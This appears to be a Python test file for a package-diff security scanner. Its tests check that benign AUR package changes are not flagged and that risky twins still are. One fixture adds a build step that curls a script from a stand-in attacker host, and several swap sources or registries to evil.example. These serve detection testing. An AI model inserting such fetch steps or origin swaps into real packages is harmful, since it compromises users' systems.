"""Benign shapes from the 2026-12-27 watcher triage.

Each test pins a false-positive shape the scored-MFP rules read in the
27/12 triage, beside the twin that must keep firing.
"""

from __future__ import annotations

import json
import sys
import difflib
from pathlib import Path

_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(_ROOT / "scripts"))
sys.path.insert(0, str(_ROOT))

from calibration_gates import shipped_config  # noqa: E402

from trustsight.analysis import scan_diff  # noqa: E402
from trustsight.analysis.entropy import entropy_findings  # noqa: E402
from trustsight.analysis.longitudinal import _h049_findings  # noqa: E402
from trustsight.analysis.structural import _structural_findings  # noqa: E402
from trustsight.analysis.structural._hygiene import capability_in_diff  # noqa: E402
from trustsight.analysis.temporal import _revival_diff_is_risky  # noqa: E402
from trustsight.config import load_config, load_rules  # noqa: E402
from trustsight.differ._sources import extract_urls_from_diff  # noqa: E402
from trustsight.full_aur.properties import PropertyBreak  # noqa: E402
from trustsight.scoring import calculate_score  # noqa: E402
from trustsight.schema import NoveltyContext  # noqa: E402


_HEAD = """pkgname=p
pkgver=1.0
pkgrel=1
source=('https://e.example/x.tar.gz')
sha256sums=('SKIP')
"""


def _ids(diff, current_text=None, package_name="p", manifest=None):
    with shipped_config():
        fact = scan_diff(
            diff, rules=load_rules(), config=load_config(),
            package_name=package_name, current_text=current_text,
            tree_manifest=manifest,
        )
    return {e.rule_id for e in fact.score_breakdown}


def _new_file(body: str, path: str = "PKGBUILD") -> str:
    lines = body.strip("\n").splitlines()
    added = "".join("+" + line + "\n" for line in lines)
    return (f"--- /dev/null\n+++ b/{path}\n"
            f"@@ -0,0 +1,{len(lines)} @@\n{added}")


def _break(key, old, new):
    return PropertyBreak(
        key=key, old_value=json.dumps(sorted(old)),
        new_value=json.dumps(sorted(new)), stable_for_n=20, weight=15,
    )


def _collect_entropy(diff_text: str, config: dict) -> set[str]:
    emitted: list[str] = []
    entropy_findings(
        diff_text, config,
        lambda rule_id, *args, **kwargs: emitted.append(rule_id),
    )
    return set(emitted)


# --- NOVELTY and SOURCE_BUCKET are context, not scored findings ------------

def test_novelty_and_source_bucket_are_context_only():
    novelty = NoveltyContext(
        url_first_seen_globally=True,
        url_first_seen_in_this_package=True,
        maintainer_first_seen_for_this_package=True,
        observation_count=50,
    )
    config = {
        "severity_weights": {"MEDIUM": 15},
        "novelty_weights": {
            "url_first_globally": 10, "url_first_in_package": 5,
            "maintainer_first_in_package": 15,
        },
        "source_bucket_weights": {"unknown": 20},
    }
    score, breakdown, _level = calculate_score(
        [], {"https://evil.example/x.tar.gz": "unknown"}, novelty, config,
    )
    assert score == 0
    rows = [e for e in breakdown if e.rule_id in ("NOVELTY", "SOURCE_BUCKET")]
    assert rows and all(e.weight == 0 and e.severity == "INFO" for e in rows)


# --- U011: transitive lockfile churn is not a declared origin change -------

def _package_lock(version: str, registry: str = "registry.npmjs.org") -> str:
    return (
        "{\n"
        ' "packages": {\n'
        '  "node_modules/foo": {\n'
        f'   "version": "{version}",\n'
        f'   "resolved": "https://{registry}/foo/-/foo-{version}.tgz"\n'
        "  }\n"
        " }\n"
        "}\n"
    )


def _replace_diff(path: str, old: str, new: str) -> str:
    body = [f"@@ -1,{len(old.splitlines())} +1,{len(new.splitlines())} @@"]
    body += ["-" + line for line in old.splitlines()]
    body += ["+" + line for line in new.splitlines()]
    return f"--- a/{path}\n+++ b/{path}\n" + "\n".join(body) + "\n"


def test_u011_ignores_lockfile_same_registry_version_churn():
    old = _package_lock("1.6.1")
    new = _package_lock("1.6.2")
    manifest = [("PKGBUILD", b"x"), ("package-lock.json", old.encode())]
    assert "U011" not in _ids(
        _replace_diff("package-lock.json", old, new), _HEAD, manifest=manifest,
    )


def test_u011_still_fires_when_lockfile_registry_host_moves():
    old = _package_lock("1.6.1")
    new = _package_lock("1.6.1", registry="registry.evil.example")
    manifest = [("PKGBUILD", b"x"), ("package-lock.json", old.encode())]
    assert "U011" in _ids(
        _replace_diff("package-lock.json", old, new), _HEAD, manifest=manifest,
    )


def test_u011_still_fires_on_declared_git_origin_change():
    diff = (
        "--- a/Cargo.toml\n+++ b/Cargo.toml\n@@ -1,2 +1,2 @@\n"
        " [dependencies]\n"
        '-foo = { git = "https://github.com/good/foo", tag = "v1" }\n'
        '+foo = { git = "https://evil.example/foo", tag = "v1" }\n'
    )
    assert "U011" in _ids(diff)


# --- U003: lockfile metadata is not a new declared upstream source --------

def test_u003_ignores_lockfile_only_hosts():
    old = _package_lock("1.6.1")
    new = _package_lock("1.6.2", registry="evil.example")
    manifest = [("PKGBUILD", b"x"), ("package-lock.json", old.encode())]
    assert "U003" not in _ids(
        _replace_diff("package-lock.json", old, new), _HEAD, manifest=manifest,
    )


def test_u003_still_fires_on_declared_git_dependency():
    diff = (
        "--- a/Cargo.toml\n+++ b/Cargo.toml\n@@ -1,1 +1,2 @@\n"
        " [dependencies]\n"
        '+foo = { git = "https://evil.example/foo", tag = "v1" }\n'
    )
    assert "U003" in _ids(diff)


# --- E002: checksum arrays, lockfiles and minified blobs are not payloads --

def test_e002_ignores_lockfile_and_minified_content():
    token = "A" * 80
    lock_diff = (
        "--- /dev/null\n+++ b/package-lock.json\n@@ -0,0 +1,1 @@\n"
        f"+{token} {token} {token}\n"
    )
    min_diff = (
        "--- /dev/null\n+++ b/dist/app.min.js\n@@ -0,0 +1,1 @@\n"
        f"+{token} {token} {token}\n"
    )
    config = {"thresholds": {"e002": {"min_fraction": 0.5}}}
    assert "E002" not in _collect_entropy(lock_diff, config)
    assert "E002" not in _collect_entropy(min_diff, config)


def test_e002_still_fires_on_encoded_authored_content():
    token = "A" * 80
    diff = (
        "--- /dev/null\n+++ b/build.sh\n@@ -0,0 +1,1 @@\n"
        f"+{token} {token} {token} short\n"
    )
    config = {"thresholds": {"e002": {"min_fraction": 0.5}}}
    assert "E002" in _collect_entropy(diff, config)


# --- E003: generated identifiers and lockfiles are not packed identifiers --

def test_e003_ignores_generated_identifiers_and_lockfiles():
    generated = (
        "--- /dev/null\n+++ b/PKGBUILD\n@@ -0,0 +1,3 @@\n"
        "+_commit=deadbeefcafebabe01234567\n"
        "+_gradio=6.32.0\n"
        "+_gradio_client=2.7.2\n"
    )
    lock = (
        "--- /dev/null\n+++ b/package-lock.json\n@@ -0,0 +1,3 @@\n"
        "+_qwerty=1\n+_asdfgh=2\n+_zxcvbn=3\n"
    )
    config = {"thresholds": {"e003": {"max_entropy": 4.0}}}
    assert "E003" not in _collect_entropy(generated, config)
    assert "E003" not in _collect_entropy(lock, config)


def test_e003_still_fires_on_packed_identifier_names():
    diff = (
        "--- /dev/null\n+++ b/PKGBUILD\n@@ -0,0 +1,4 @@\n"
        "+_qwerty=1\n+_asdfgh=2\n+_zxcvbn=3\n+_xcvb=4\n"
    )
    config = {"thresholds": {"e003": {"max_entropy": 4.0}}}
    assert "E003" in _collect_entropy(diff, config)


# --- C001: a verified repack corroborates every changed checksum slot ------

_MULTI_OLD = """\
pkgname=demo
pkgver=1.0
pkgrel=1
source=('https://e.example/a.tar.gz' 'https://e.example/b.tar.gz')
sha256sums=('%s' '%s')
""" % ("a" * 64, "b" * 64)

_MULTI_NEW = _MULTI_OLD.replace("b" * 64, "c" * 64)


def _diff_text(old: str, new: str) -> str:
    return "".join(
        difflib.unified_diff(
            old.splitlines(keepends=True), new.splitlines(keepends=True),
            fromfile="a/PKGBUILD", tofile="b/PKGBUILD",
        )
    )


def _c001_findings(new_text: str, diff: str, verified=frozenset()):
    return [
        f for f in _structural_findings(
            diff, extract_urls_from_diff(diff), package_name="demo",
            current_text=new_text, verified_upstream_hashes=verified,
        )
        if f["rule_id"] == "C001"
    ]


def test_c001_verified_repack_downgrades_multi_source_checksum(monkeypatch):
    monkeypatch.setattr(
        "trustsight.ioc_baseline.match_upstream_hash", lambda key: [],
    )
    diff = _diff_text(_MULTI_OLD, _MULTI_NEW)
    key = f"https://e.example/b.tar.gz|1.0|{'c' * 64}"
    findings = _c001_findings(_MULTI_NEW, diff, verified=frozenset({key}))
    assert findings and findings[0]["severity"] == "INFO"
    assert findings[0].get("weight_override") == 0


def test_c001_unexplained_checksum_swap_stays_high(monkeypatch):
    monkeypatch.setattr(
        "trustsight.ioc_baseline.match_upstream_hash", lambda key: [],
    )
    diff = _diff_text(_MULTI_OLD, _MULTI_NEW)
    findings = _c001_findings(_MULTI_NEW, diff)
    assert findings and findings[0]["severity"] == "HIGH"


# --- H049: a version release/mirror is not a standing-source hijack --------

def test_h049_ignores_version_move_and_documented_mirror():
    host = _break("source_hosts", {"nightly.link"}, {"github.com"})
    assert not _h049_findings(
        [host], diff_text="-pkgver=1.0\n+pkgver=1.1\n",
        version_moved=True,
    )
    mirror = _break("source_hosts", {"nightly.link"}, {"github.com"})
    assert not _h049_findings(
        [mirror],
        diff_text='+_mirror="owner/repo-mirror"\n'
                  '+source=("https://github.com/${_mirror}/x.tar.gz")\n',
    )


def test_h049_still_fires_on_stable_origin_replacement():
    b = _break("source_hosts", {"github.com"}, {"evil.example"})
    assert _h049_findings(
        [b], diff_text='+source=("https://evil.example/x.tar.gz")\n',
    )


# --- H022: revival needs a risky diff, not a routine release ----------------

def test_h022_ignores_routine_revival_diff():
    routine = "-pkgver=1.0\n+pkgver=2.0\n-sha256sums=('a')\n+sha256sums=('b')\n"
    assert not _revival_diff_is_risky(routine, None)
    assert capability_in_diff(routine, None) is None


def test_h022_still_fires_on_revival_that_adds_a_fetch():
    risky = (
        "+build() {\n"
        "+  curl -fsSL https://evil.example/i.sh -o i.sh\n"
        "+}\n"
    )
    assert _revival_diff_is_risky(risky, None)


# --- D003: check-only tooling is not a build-time network reach ------------

def test_d003_ignores_checkdepends_but_keeps_makedepends():
    check_only = _HEAD.replace(
        "pkgrel=1\n", "pkgrel=1\ncheckdepends=('npm')\n",
    )
    build_only = _HEAD.replace(
        "pkgrel=1\n", "pkgrel=1\nmakedepends=('npm')\n",
    )
    assert "D003" not in _ids(_new_file(check_only))
    assert "D003" in _ids(_new_file(build_only))


# --- H030: a routine heavy dependency set is not novel expansion ------------

def test_h030_ignores_routine_heavy_dependency_set(monkeypatch):
    monkeypatch.setattr(
        "trustsight.analysis.base.dependency_observation_counts",
        lambda names: {name: 1000 for name in names},
    )
    diff = (
        "--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1,2 +1,3 @@\n"
        " pkgname=p\n pkgver=1.0\n"
        "+depends=('bash' 'coreutils' 'glibc' 'python' 'zlib')\n"
    )
    assert "H030" not in _ids(diff)


def test_h030_still_fires_on_novel_dependency_set(monkeypatch):
    monkeypatch.setattr(
        "trustsight.analysis.base.dependency_observation_counts",
        lambda names: {},
    )
    diff = (
        "--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1,2 +1,3 @@\n"
        " pkgname=p\n pkgver=1.0\n"
        "+depends=('novel-one' 'novel-two' 'novel-three')\n"
    )
    assert "H030" in _ids(diff)


# --- H063: a documented epoch migration is report-only ----------------------

def test_h063_documented_epoch_migration_is_info():
    with shipped_config():
        fact = scan_diff(
            "--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1,2 +1,4 @@\n"
            " pkgname=p\n pkgver=1.0\n"
            "+# Earlier releases were versioned by date; migrate to epoch=1.\n"
            "+epoch=1\n",
            rules=load_rules(), config=load_config(), package_name="p",
        )
    hits = [e for e in fact.score_breakdown if e.rule_id == "H063"]
    assert hits and hits[0].severity == "INFO" and hits[0].weight == 0


def test_h063_undocumented_epoch_still_fires():
    assert "H063" in _ids(
        "--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1,2 +1,3 @@\n"
        " pkgname=p\n pkgver=1.0\n+epoch=1\n"
    )


# --- C014: duplicate SKIPs / pre-existing parity are not slot reordering ---

_TENACITY_SKIP = """\
--- a/PKGBUILD
+++ b/PKGBUILD
@@ -1,6 +1,8 @@
 pkgname=demo
 pkgver=1.0
-source=('git+https://a.example/x.git' 'lib::git+https://a.example/lib.git')
-sha256sums=('SKIP' 'SKIP')
+source=('git+https://a.example/x.git'
+        'git+https://b.example/y.git'
+        'lib::git+https://a.example/lib.git')
+sha256sums=('SKIP'
+            'SKIP'
+            'SKIP')
"""

_EFFECTCRAFT_PARITY = """\
--- a/PKGBUILD
+++ b/PKGBUILD
@@ -1,4 +1,4 @@
 pkgname=demo
 pkgver=1.0
-source=('a.tar.gz' 'b.tar.gz')
-sha256sums=('aa')
+source=('a.tar.gz' 'b.tar.gz' 'c.tar.gz')
+sha256sums=('aa' 'bb')
"""


def test_c014_ignores_ambiguous_skip_and_pre_existing_parity():
    assert "C014" not in _ids(_TENACITY_SKIP)
    assert "C014" not in _ids(_EFFECTCRAFT_PARITY)


def test_c014_still_fires_on_a_real_reorder_with_content_change():
    diff = (
        "--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1,7 +1,7 @@\n"
        " pkgname=demo\n pkgver=1.0\n sha256sums=(\n"
        "-'aaaa'\n-'bbbb'\n-'cccc'\n"
        "+'cccc'\n+'aaaa'\n+'dddd'\n )\n"
    )
    assert "C014" in _ids(diff)
